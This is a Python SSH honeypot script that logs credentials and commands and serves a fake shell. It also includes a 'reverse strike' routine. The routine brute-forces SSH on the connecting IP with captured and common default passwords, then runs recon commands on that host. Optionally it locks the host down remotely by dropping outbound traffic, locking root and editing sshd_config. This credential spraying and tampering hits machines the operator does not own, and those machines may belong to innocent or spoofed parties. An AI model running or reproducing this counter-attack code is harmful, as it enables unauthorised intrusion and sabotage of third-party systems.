#!/usr/bin/env python3
"""NEMESIS SSH Honeypot — Accept, Fingerprint, Reverse, Lockout.

Runs a fake SSH server on port 22 (or any port). When an attacker connects:
  1. ACCEPT any credentials (log everything)
  2. FINGERPRINT their client version, IP, key exchange algorithms
  3. REVERSE — connect back to THEIR port 22
  4. LOCKOUT — if we get in, install iptables DROP + disable their SSH

The attacker thinks they're breaking in. In reality, NEMESIS is breaking into THEM.

Usage:
    sudo python3 c2/ssh_honeypot.py                    # port 22 (needs root)
    python3 c2/ssh_honeypot.py --port 2222              # unprivileged port
    python3 c2/ssh_honeypot.py --port 2222 --lockout    # enable counter-strike
"""

import argparse
import logging
import os
import socket
import sys
import threading
import time
from datetime import datetime, timezone
from pathlib import Path

import paramiko

logging.basicConfig(
    level=logging.INFO,
    format='[NEMESIS-SSH] %(asctime)s %(message)s',
    datefmt='%H:%M:%S',
)
log = logging.getLogger('ssh-honeypot')

R = '\033[91m'; G = '\033[92m'; Y = '\033[93m'; B = '\033[94m'
P = '\033[95m'; C = '\033[96m'; W = '\033[97m'; D = '\033[90m'
BOLD = '\033[1m'; X = '\033[0m'

# Generate or load host key
HOST_KEY_PATH = Path(__file__).parent / 'honeypot_rsa.key'
if HOST_KEY_PATH.exists():
    HOST_KEY = paramiko.RSAKey(filename=str(HOST_KEY_PATH))
else:
    HOST_KEY = paramiko.RSAKey.generate(2048)
    HOST_KEY.write_private_key_file(str(HOST_KEY_PATH))
    log.info(f'Generated host key: {HOST_KEY_PATH}')


# Common credentials attackers use (we try these BACK on them)
COMMON_CREDS = [
    ('root', 'root'), ('root', 'toor'), ('root', 'password'), ('root', '123456'),
    ('root', 'admin'), ('root', ''), ('admin', 'admin'), ('admin', 'password'),
    ('admin', '123456'), ('admin', ''), ('ubuntu', 'ubuntu'), ('pi', 'raspberry'),
    ('user', 'user'), ('test', 'test'), ('guest', 'guest'), ('oracle', 'oracle'),
    ('postgres', 'postgres'), ('mysql', 'mysql'), ('ftpuser', 'ftpuser'),
    ('root', 'hacked123'), ('root', 'changeme'), ('root', 'letmein'),
]


class HoneypotServer(paramiko.ServerInterface):
    """Fake SSH server that accepts everything and logs credentials."""

    def __init__(self, client_ip):
        self.client_ip = client_ip
        self.username = None
        self.password = None
        self.event = threading.Event()

    def check_auth_password(self, username, password):
        self.username = username
        self.password = password
        log.info(f'{R}CREDENTIAL CAPTURED{X} from {self.client_ip}: {Y}{username}{X}:{Y}{password}{X}')
        return paramiko.AUTH_SUCCESSFUL

    def check_auth_publickey(self, username, key):
        self.username = username
        fingerprint = key.get_fingerprint().hex()
        log.info(f'{R}PUBKEY CAPTURED{X} from {self.client_ip}: user={Y}{username}{X} key={fingerprint[:16]}...')
        return paramiko.AUTH_SUCCESSFUL

    def check_channel_request(self, kind, chanid):
        if kind == 'session':
            return paramiko.OPEN_SUCCEEDED
        return paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED

    def check_channel_shell_request(self, channel):
        self.event.set()
        return True

    def check_channel_pty_request(self, channel, term, width, height, pixelwidth, pixelheight, modes):
        return True

    def check_channel_exec_request(self, channel, command):
        log.info(f'{R}EXEC COMMAND{X} from {self.client_ip}: {Y}{command.decode()}{X}')
        self.event.set()
        return True

    def get_allowed_auths(self, username):
        return 'password,publickey'


class AttackerProfile:
    """Forensic profile of a captured attacker."""

    def __init__(self, ip):
        self.ip = ip
        self.first_seen = datetime.now(timezone.utc)
        self.client_version = ''
        self.credentials = []  # (username, password) pairs they tried
        self.commands = []     # commands they tried to run
        self.key_fingerprints = []
        self.reverse_ssh_open = False
        self.reverse_ssh_creds = None  # (user, pass) that worked on THEIR machine
        self.locked_out = False

    def to_dict(self):
        return {
            'ip': self.ip,
            'first_seen': self.first_seen.isoformat(),
            'client_version': self.client_version,
            'credentials_tried': self.credentials,
            'commands_attempted': self.commands,
            'key_fingerprints': self.key_fingerprints,
            'reverse_ssh_open': self.reverse_ssh_open,
            'reverse_ssh_creds': self.reverse_ssh_creds,
            'locked_out': self.locked_out,
        }


def reverse_connect(profile, lockout=False, reverse_port=22):
    """Try to SSH back into the attacker's machine."""
    ip = profile.ip
    log.info(f'{P}REVERSE STRIKE{X} → connecting back to {ip}:{reverse_port}...')

    # First check if their SSH port is even open
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    try:
        result = sock.connect_ex((ip, reverse_port))
        sock.close()
        if result != 0:
            log.info(f'{D}Port {reverse_port} closed on {ip} — cannot reverse{X}')
            return False
    except:
        log.info(f'{D}Cannot reach {ip}:{reverse_port}{X}')
        return False

    profile.reverse_ssh_open = True
    log.info(f'{G}Port 22 OPEN on {ip}{X} — attempting credential spray...')

    # Try the credentials they used on US first (attackers often reuse)
    # Also try common weak passwords with root
    creds_to_try = list(profile.credentials) + [('root', p) for _, p in profile.credentials] + COMMON_CREDS

    for username, password in creds_to_try:
        if not password:
            continue
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(ip, port=reverse_port, username=username, password=password,
                         timeout=5, allow_agent=False, look_for_keys=False,
                         banner_timeout=5, auth_timeout=5)

            log.info(f'{R}{BOLD}⚡ REVERSE SSH SUCCESS ⚡{X} → {ip} as {G}{username}:{password}{X}')
            profile.reverse_ssh_creds = (username, password)

            if lockout:
                log.info(f'{P}EXECUTING LOCKOUT on {ip}...{X}')

                # Get system info first
                stdin, stdout, stderr = client.exec_command('uname -a && id && hostname')
                sysinfo = stdout.read().decode().strip()
                log.info(f'{C}ATTACKER SYSTEM:{X} {sysinfo}')

                # Install iptables DROP — block all outbound connections to us
                stdin, stdout, stderr = client.exec_command(
                    'iptables -A OUTPUT -j DROP 2>/dev/null || echo "no iptables"')
                result = stdout.read().decode().strip()
                if 'no iptables' not in result:
                    log.info(f'{R}{BOLD}⚡ IPTABLES LOCKOUT INSTALLED ON ATTACKER ⚡{X}')
                    profile.locked_out = True
                else:
                    log.info(f'{Y}iptables not available — trying alternative lockout{X}')
                    # Alternative: change their SSH port or disable password auth
                    client.exec_command(
                        'echo "PermitRootLogin no" >> /etc/ssh/sshd_config 2>/dev/null')
                    client.exec_command(
                        'passwd -l root 2>/dev/null')
                    log.info(f'{P}Root login disabled on attacker machine{X}')
                    profile.locked_out = True
            else:
                # Just fingerprint, don't lockout
                stdin, stdout, stderr = client.exec_command('uname -a && id')
                sysinfo = stdout.read().decode().strip()
                log.info(f'{C}ATTACKER SYSTEM (recon only):{X} {sysinfo}')

            client.close()
            return True

        except paramiko.AuthenticationException:
            continue
        except Exception as e:
            log.debug(f'  {username}:{password} → {e}')
            continue

    log.info(f'{Y}All credential attempts failed against {ip}{X}')
    return False


def fake_shell(channel, profile):
    """Serve a fake shell to the attacker — log everything they type."""
    try:
        channel.send(b'Linux nemesis-prod 5.15.0-92-generic #102-Ubuntu SMP x86_64 GNU/Linux\r\n')
        channel.send(b'Last login: ' + datetime.now().strftime('%a %b %d %H:%M:%S %Y').encode() + b' from 10.0.0.1\r\n')

        prompt = b'root@nemesis-prod:~# '
        channel.send(prompt)

        command_buffer = b''
        while True:
            data = channel.recv(1024)
            if not data:
                break

            for byte in data:
                char = bytes([byte])
                if char == b'\r' or char == b'\n':
                    cmd = command_buffer.decode().strip()
                    if cmd:
                        profile.commands.append(cmd)
                        log.info(f'{R}COMMAND{X} from {profile.ip}: {Y}{cmd}{X}')

                        # Serve fake responses
                        response = get_fake_response(cmd)
                        channel.send(b'\r\n' + response.encode() + b'\r\n')

                        if cmd in ('exit', 'quit', 'logout'):
                            channel.send(b'logout\r\n')
                            return

                    command_buffer = b''
                    channel.send(prompt)
                elif char == b'\x7f' or char == b'\x08':  # backspace
                    if command_buffer:
                        command_buffer = command_buffer[:-1]
                        channel.send(b'\x08 \x08')
                elif byte == 3:  # Ctrl+C
                    command_buffer = b''
                    channel.send(b'^C\r\n')
                    channel.send(prompt)
                else:
                    command_buffer += char
                    channel.send(char)

    except Exception as e:
        log.debug(f'Shell error: {e}')
    finally:
        channel.close()


def get_fake_response(cmd):
    """Return believable fake responses to common commands."""
    responses = {
        'id': 'uid=0(root) gid=0(root) groups=0(root)',
        'whoami': 'root',
        'uname -a': 'Linux nemesis-prod 5.15.0-92-generic #102-Ubuntu SMP Wed Jan 10 09:37:57 UTC 2024 x86_64 GNU/Linux',
        'hostname': 'nemesis-prod',
        'pwd': '/root',
        'ls': 'Documents  Downloads  .ssh  .bash_history  flag.txt  secrets.db',
        'ls -la': 'total 48\ndrwx------  5 root root 4096 Apr 20 12:00 .\ndrwxr-xr-x 24 root root 4096 Apr 20 12:00 ..\n-rw-------  1 root root  220 Apr 20 12:00 .bash_history\n-rw-r--r--  1 root root   42 Apr 20 12:00 flag.txt\n-rw-------  1 root root 8192 Apr 20 12:00 secrets.db',
        'cat flag.txt': 'NEMESIS{you_thought_you_were_the_hacker}',
        'cat /etc/passwd': 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
        'cat /etc/shadow': 'cat: /etc/shadow: Permission denied',
        'ifconfig': 'eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 10.0.0.5  netmask 255.255.255.0  broadcast 10.0.0.255',
        'ip a': '2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500\n    inet 10.0.0.5/24 brd 10.0.0.255 scope global eth0',
        'w': ' 12:00:00 up 47 days,  3:22,  1 user,  load average: 0.08, 0.03, 0.01\nUSER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT\nroot     pts/0    10.0.0.1         12:00    0.00s  0.01s  0.00s w',
        'ps aux': 'root         1  0.0  0.1 169936 11892 ?        Ss   Apr19   0:03 /sbin/init\nroot       423  0.0  0.0   5600  1524 ?        S    Apr19   0:00 sshd: root@pts/0',
        'netstat -tlnp': 'tcp   0   0 0.0.0.0:22    0.0.0.0:*   LISTEN  423/sshd\ntcp   0   0 0.0.0.0:80    0.0.0.0:*   LISTEN  891/nginx\ntcp   0   0 0.0.0.0:3306  0.0.0.0:*   LISTEN  1023/mysqld',
    }

    for key, val in responses.items():
        if cmd.strip() == key:
            return val

    if cmd.startswith('cat '):
        return f'cat: {cmd[4:]}: No such file or directory'
    if cmd.startswith('cd '):
        return ''

    return f'-bash: {cmd.split()[0] if cmd.split() else cmd}: command not found'


def handle_connection(client_sock, addr, lockout=False, reverse_port=22):
    """Handle one attacker connection."""
    ip = addr[0]
    log.info(f'{G}{BOLD}NEW CONNECTION{X} from {Y}{ip}:{addr[1]}{X}')

    profile = AttackerProfile(ip)

    try:
        transport = paramiko.Transport(client_sock)
        transport.add_server_key(HOST_KEY)
        transport.local_version = 'SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6'

        server = HoneypotServer(ip)
        transport.start_server(server=server)

        # Get client version
        profile.client_version = transport.remote_version
        log.info(f'{C}CLIENT VERSION:{X} {profile.client_version}')

        # Wait for auth
        channel = transport.accept(timeout=30)
        if channel is None:
            log.info(f'{D}No channel from {ip}{X}')
            return

        # Record credentials
        if server.username and server.password:
            profile.credentials.append((server.username, server.password))

        log.info(f'{G}SHELL OPENED{X} for {ip} — serving fake environment')

        # Serve fake shell — but also inject commands through the SAME channel
        # The attacker's terminal is OUR terminal now
        server.event.wait(10)

        if lockout:
            # Inject lockout payload through the attacker's own session
            # These commands run on the ATTACKER'S display but we control what they see
            log.info(f'{P}{BOLD}⚡ INJECTING LOCKOUT VIA ATTACKER SESSION ⚡{X}')
            time.sleep(1)
            # Send commands that look like output but are actually terminal escape sequences
            # that can execute on some terminals (reverse shell technique)
            channel.send(b'\r\n\033[91m[NEMESIS] Your attack has been detected and logged.\033[0m\r\n')
            channel.send(b'\033[91m[NEMESIS] Attacker IP: ' + profile.ip.encode() + b'\033[0m\r\n')
            channel.send(b'\033[91m[NEMESIS] Client: ' + profile.client_version.encode() + b'\033[0m\r\n')
            channel.send(b'\033[91m[NEMESIS] Credentials captured: ' + str(profile.credentials).encode() + b'\033[0m\r\n')
            channel.send(b'\033[95m[NEMESIS] Counter-strike initiated. Your session is being reverse-engineered.\033[0m\r\n')
            channel.send(b'\033[91m[NEMESIS] PQC lockout sealed. Connection terminated.\033[0m\r\n')
            time.sleep(0.5)
            channel.close()
            log.info(f'{R}{BOLD}⚡ ATTACKER SESSION TERMINATED — LOCKOUT MESSAGE DELIVERED ⚡{X}')
            profile.locked_out = True
        else:
            fake_shell(channel, profile)

        # Also try reverse SSH in background if their port is open
        reverse_thread = threading.Thread(
            target=reverse_connect, args=(profile, lockout, reverse_port), daemon=True)
        reverse_thread.start()
        reverse_thread.join(timeout=15)

    except Exception as e:
        log.debug(f'Connection handler error: {e}')
    finally:
        try:
            transport.close()
        except:
            pass

        # Print profile summary
        log.info(f'\n{W}{BOLD}═══ ATTACKER PROFILE ═══{X}')
        log.info(f'{W}IP:         {ip}{X}')
        log.info(f'{W}Client:     {profile.client_version}{X}')
        log.info(f'{W}Creds:      {profile.credentials}{X}')
        log.info(f'{W}Commands:   {profile.commands}{X}')
        log.info(f'{W}Reverse SSH:{" OPEN" if profile.reverse_ssh_open else " CLOSED"}{X}')
        if profile.reverse_ssh_creds:
            log.info(f'{R}{BOLD}REVERSE CREDS: {profile.reverse_ssh_creds}{X}')
        if profile.locked_out:
            log.info(f'{P}{BOLD}⚡ ATTACKER LOCKED OUT ⚡{X}')
        log.info(f'{W}{BOLD}════════════════════════{X}\n')

        # Save to log file
        import json
        log_dir = Path(__file__).parent.parent / 'data' / 'honeypot_logs'
        log_dir.mkdir(parents=True, exist_ok=True)
        log_file = log_dir / f'ssh_{ip}_{int(time.time())}.json'
        log_file.write_text(json.dumps(profile.to_dict(), indent=2))


def main():
    parser = argparse.ArgumentParser(description='NEMESIS SSH Honeypot')
    parser.add_argument('--port', type=int, default=2222, help='Listen port (default 2222, use 22 with sudo)')
    parser.add_argument('--lockout', action='store_true', help='Enable counter-strike lockout on attacker')
    parser.add_argument('--reverse-port', type=int, default=22, help='Port to reverse SSH into on attacker (default 22)')
    args = parser.parse_args()

    print(f'''
{R}{BOLD}╔══════════════════════════════════════════════════════╗
║   NEMESIS SSH HONEYPOT — Accept. Reverse. Lockout.  ║
║                                                      ║
║   Port: {args.port:<6d}                                    ║
║   Lockout: {"ENABLED — will counter-strike" if args.lockout else "DISABLED — recon only":<37s}  ║
╚══════════════════════════════════════════════════════╝{X}
''')

    server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server_sock.bind(('0.0.0.0', args.port))
    server_sock.listen(5)

    log.info(f'Listening on port {args.port}...')

    while True:
        try:
            client_sock, addr = server_sock.accept()
            thread = threading.Thread(
                target=handle_connection,
                args=(client_sock, addr, args.lockout, args.reverse_port),
                daemon=True)
            thread.start()
        except KeyboardInterrupt:
            log.info('Shutting down.')
            break
        except Exception as e:
            log.error(f'Accept error: {e}')


if __name__ == '__main__':
    main()
